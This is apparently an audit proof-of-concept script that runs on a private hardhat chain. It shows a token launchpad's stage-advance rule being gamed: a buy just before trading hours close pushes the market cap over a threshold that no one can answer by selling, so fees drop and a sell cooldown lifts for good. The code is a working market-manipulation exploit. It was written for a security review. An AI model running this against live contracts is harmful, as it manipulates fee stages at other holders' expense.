// Review 19 PoC: STAGE_HOLD (review 14 finding 3's fix) assumes the market can answer a pushed market cap within 10
// minutes by selling to the curve. When the coin's own time rule closes trading (trading hours here; weekdays and the
// red-light module work the same way), nobody can sell, so a buy placed just before the close holds the mark for the
// whole closure at no risk. advanceStage then moves the stage up for good, and the buyer sells back when trading
// reopens. The cost is the two curve fees.
// Runs on its own private hardhat chain (port 18613, chain 31337, no fork) with real Uniswap v3, deployed as in
// test/v5.test.mjs. It starts and stops the node itself.
//   cp audits/poc/19-stage-closed-hours.mjs /tmp/attack/poc/ && cd /tmp/attack && node poc/19-stage-closed-hours.mjs
import fs from "node:fs";
import { spawn } from "node:child_process";
import { createPublicClient, createWalletClient, createTestClient, http, parseEther, formatEther, decodeEventLog, keccak256, encodeAbiParameters } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";

const PORT = 18613, RPC = `http://127.0.0.1:${PORT}`;
const A = (n) => JSON.parse(fs.readFileSync(`build/${n}.json`, "utf8"));
const U = (p) => JSON.parse(fs.readFileSync(`node_modules/@uniswap/${p}`, "utf8"));
const Factory = U("v3-core/artifacts/contracts/UniswapV3Factory.sol/UniswapV3Factory.json");
const PoolArt = U("v3-core/artifacts/contracts/UniswapV3Pool.sol/UniswapV3Pool.json");
const NPM = U("v3-periphery/artifacts/contracts/NonfungiblePositionManager.sol/NonfungiblePositionManager.json");
const Token = A("LatchTokenV5"), Core = A("LatchPadV5"), Ext = A("LatchPadV5Ext"), Drop = A("LatchDrop"), Weth = A("WHYPE9"), Coin = A("MockCoin"), Cooldown = A("RuleSellCooldown");
const merge = (...abis) => { const out = [], seen = new Set(); for (const e of abis.flat()) { const k = `${e.type}:${e.name}`; if (e.type === "constructor" || seen.has(k)) continue; seen.add(k); out.push(e); } return out; };
const PadAbi = merge(Core.abi, Ext.abi, Token.abi.filter((e) => e.type === "error"));
const TokAbi = merge(Token.abi, Cooldown.abi.filter((e) => e.type === "error"));
const chain = { id: 31337, name: "private", nativeCurrency: { name: "HYPE", symbol: "HYPE", decimals: 18 }, rpcUrls: { default: { http: [RPC] } } };
const pub = createPublicClient({ chain, transport: http(RPC) });
const tc = createTestClient({ chain, mode: "hardhat", transport: http(RPC) });
const node = spawn("npx", ["hardhat", "node", "--port", String(PORT), "--config", "hardhat.config.cjs"], { stdio: "ignore", env: { ...process.env, FORK_URL: "" }, detached: true });
const stop = () => { try { process.kill(-node.pid); } catch {} };
process.on("exit", stop);
for (let i = 0; i < 120; i++) { try { await pub.getChainId(); break; } catch { await new Promise((r) => setTimeout(r, 500)); } }
if ((await pub.getChainId()) !== 31337) throw new Error("not the private chain");

const acct = () => privateKeyToAccount(generatePrivateKey());
const [deployer, creator, alice, attacker, bob, keeper, treasury, zap] = Array.from({ length: 8 }, acct);
for (const a of [deployer, creator, alice, attacker, bob, keeper]) await tc.setBalance({ address: a.address, value: parseEther("1000000") });
const w = (a) => createWalletClient({ account: a, chain, transport: http(RPC) });
const NOFEE = { maxFeePerGas: 0n, maxPriorityFeePerGas: 0n };
const wait = (hash) => pub.waitForTransactionReceipt({ hash });
const deploy = async (art, args = []) => (await wait(await w(deployer).deployContract({ abi: art.abi, bytecode: art.bytecode, args, ...NOFEE }))).contractAddress;
const read = (address, abi, functionName, args = []) => pub.readContract({ address, abi, functionName, args });
const errOf = (e) => { for (let x = e; x; x = x.cause) if (x.data?.errorName) return x.data.errorName; return "reverted"; };
async function send(a, address, abi, functionName, args = [], value) {
  const r = await wait(await w(a).writeContract({ address, abi, functionName, args, value, gas: 15_000_000n, ...NOFEE }));
  if (r.status !== "success") throw new Error(`${functionName} reverted`);
  return r;
}
const events = (r, name) => r.logs.map((l) => { try { return decodeEventLog({ abi: PadAbi, ...l }); } catch { return null; } }).filter((x) => x?.eventName === name);
const E = 10n ** 18n, M = 1_000_000n * E, ZERO = "0x0000000000000000000000000000000000000000";
const at = async (ts) => { await tc.setNextBlockTimestamp({ timestamp: BigInt(ts) }); await tc.mine({ blocks: 1 }); };
const nowTs = async () => Number((await pub.getBlock()).timestamp);
const hhmm = (t) => new Date(t * 1000).toISOString().slice(11, 19) + " UTC";

const weth = await deploy(Weth), latch = await deploy(Coin), factory = await deploy(Factory);
const npm = await deploy(NPM, [factory, weth, deployer.address]);
const cooldown = await deploy(Cooldown), drop = await deploy(Drop);
const VAULT_HASH = keccak256("0x01");
const impl = await deploy(Token, [VAULT_HASH]);
const common = [impl, parseEther("0.1"), weth, latch, treasury.address, ZERO, ZERO, factory, npm, keccak256(PoolArt.bytecode), { manager: weth, fee: 3000, tickSpacing: 60, hooks: ZERO }, drop];
const ext = await deploy(Ext, common);
const pad = await deploy(Core, [...common, [cooldown], [drop], ext, zap.address]);

// Start at 13:00:00 UTC on a fresh day; the coin trades 13:00-14:00 UTC only (hoursStart 13, hoursEnd 14)
let t = await nowTs();
const day = Math.floor(t / 86400) + 1;
await at(day * 86400 + 13 * 3600);
const claims = { flags: 8, maxTx: 0n, capStart: 0n, capEnd: 0n, rampSecs: 0, openTs: 0n, unlockTs: 0n, hoursStart: 13, hoursEnd: 14, weekdayMask: 0, lot: 0n };
const stages = [
  { mcap: 0n, feeBps: 300, creatorBps: 10000, rewardsBps: 0, burnBps: 0 },  // stage index 0: 3% fee, all to the creator
  { mcap: 40n * E, feeBps: 10, creatorBps: 10000, rewardsBps: 0, burnBps: 0 }, // stage index 1 (from 40 HYPE): 0.1%
];
const rules = [{ id: 0, params: encodeAbiParameters([{ type: "uint32" }], [3600]), fromStage: 0, untilStage: 1 }]; // sell cooldown, stage index 0 only
const L = { name: "Hours", symbol: "HRS", uri: "", supply: 1_000_000_000n * E, claims, quote: weth, virtualQuote: 30n * E, sniperBps: 0, sniperSecs: 0, rules, stages,
  payees: [{ to: creator.address, bps: 10000 }], extra: { refBps: 0, loyaltyBps: 0, loyaltySecs: 0 }, dropCfg: { bps: 0, root: "0x" + "00".repeat(32), holdersOf: ZERO, snapshotBlock: 0n }, pqCommit: "0x" + "00".repeat(32) };
const token = events(await send(creator, pad, PadAbi, "launch", [L], parseEther("0.1")), "Launched")[0].args.token;
const buy = async (a, n) => { const [c, f] = await read(pad, PadAbi, "quoteBuy", [token, n]); return send(a, pad, PadAbi, "buy", [token, n, c + f, 10n ** 12n], c + f); };
const sellTry = (a, n) => pub.simulateContract({ account: a, address: pad, abi: PadAbi, functionName: "sell", args: [token, n, 0n, a.address, 10n ** 12n] }).then(() => "would pass", errOf);
const mcap = async () => formatEther(await read(pad, PadAbi, "mcapOf", [token]));
const st = async () => `stage ${await read(pad, PadAbi, "stageOf", [token])}, fee ${await read(pad, PadAbi, "feeNow", [token])} bps, cooldown rule on: ${await read(token, TokAbi, "ruleActive", [0n])}`;
console.log(`coin ${token}: trades 13:00-14:00 UTC; stage index 1 from 40 HYPE market cap (fee 3% -> 0.1%, sell cooldown switches off). ${await st()}, mcap ${await mcap()} HYPE`);

await buy(bob, 20n * M); // an ordinary holder
// 13:59:00: the attacker pushes the market cap over the mark
await at(day * 86400 + 13 * 3600 + 59 * 60);
const b0 = await pub.getBalance({ address: attacker.address });
const amt = 120n * M;
const r = await buy(attacker, amt);
console.log(`${hhmm(await nowTs())} attacker buys ${amt / E} coins: mcap ${await mcap()} HYPE, StagePending: ${events(r, "StagePending").length === 1}`);
// 14:00:30: trading is closed; bob cannot sell, so the clock cannot be stopped
await at(day * 86400 + 14 * 3600 + 30);
console.log(`${hhmm(await nowTs())} bob tries to sell to stop the clock: ${await sellTry(bob, 20n * M)}; attacker can't sell either: ${await sellTry(attacker, amt)}`);
// 14:09:01: ten minutes after the crossing, anyone moves the stage up
await at(day * 86400 + 13 * 3600 + 59 * 60 + 601);
const r2 = await send(keeper, pad, PadAbi, "advanceStage", [token]);
console.log(`${hhmm(await nowTs())} advanceStage: StageReached ${events(r2, "StageReached").length === 1}; ${await st()}`);
// next day 13:00:00: trading reopens and the attacker sells everything back (sell cooldown is off at stage index 1)
await at((day + 1) * 86400 + 13 * 3600);
await send(attacker, pad, PadAbi, "sell", [token, amt, 0n, attacker.address, 10n ** 12n]);
console.log(`${hhmm(await nowTs())} next day: attacker sells all ${amt / E} back. mcap ${await mcap()} HYPE; ${await st()}`);
console.log(`attacker's net cost: ${formatEther(b0 - (await pub.getBalance({ address: attacker.address })))} HYPE (gas price 0)`);

// control, same coin settings, the same buy one hour before the close: a sell stops the clock
const L2 = { ...L, name: "Hours2", symbol: "HR2", rules: [] };
await at((day + 2) * 86400 + 13 * 3600);
const t2 = events(await send(creator, pad, PadAbi, "launch", [L2], parseEther("0.1")), "Launched")[0].args.token;
const [c2, f2] = await read(pad, PadAbi, "quoteBuy", [t2, 20n * M]);
await send(bob, pad, PadAbi, "buy", [t2, 20n * M, c2 + f2, 10n ** 12n], c2 + f2);
const [c3, f3] = await read(pad, PadAbi, "quoteBuy", [t2, amt]);
await send(attacker, pad, PadAbi, "buy", [t2, amt, c3 + f3, 10n ** 12n], c3 + f3);
await at((day + 2) * 86400 + 13 * 3600 + 120);
await send(bob, pad, PadAbi, "sell", [t2, 20n * M, 0n, bob.address, 10n ** 12n]);
await at((day + 2) * 86400 + 13 * 3600 + 900);
await send(keeper, pad, PadAbi, "advanceStage", [t2]);
console.log(`control (open market): bob's sell 2 minutes later stops the clock; 15 minutes on the coin is at stage ${await read(pad, PadAbi, "stageOf", [t2])}`);
stop();
process.exit(0);
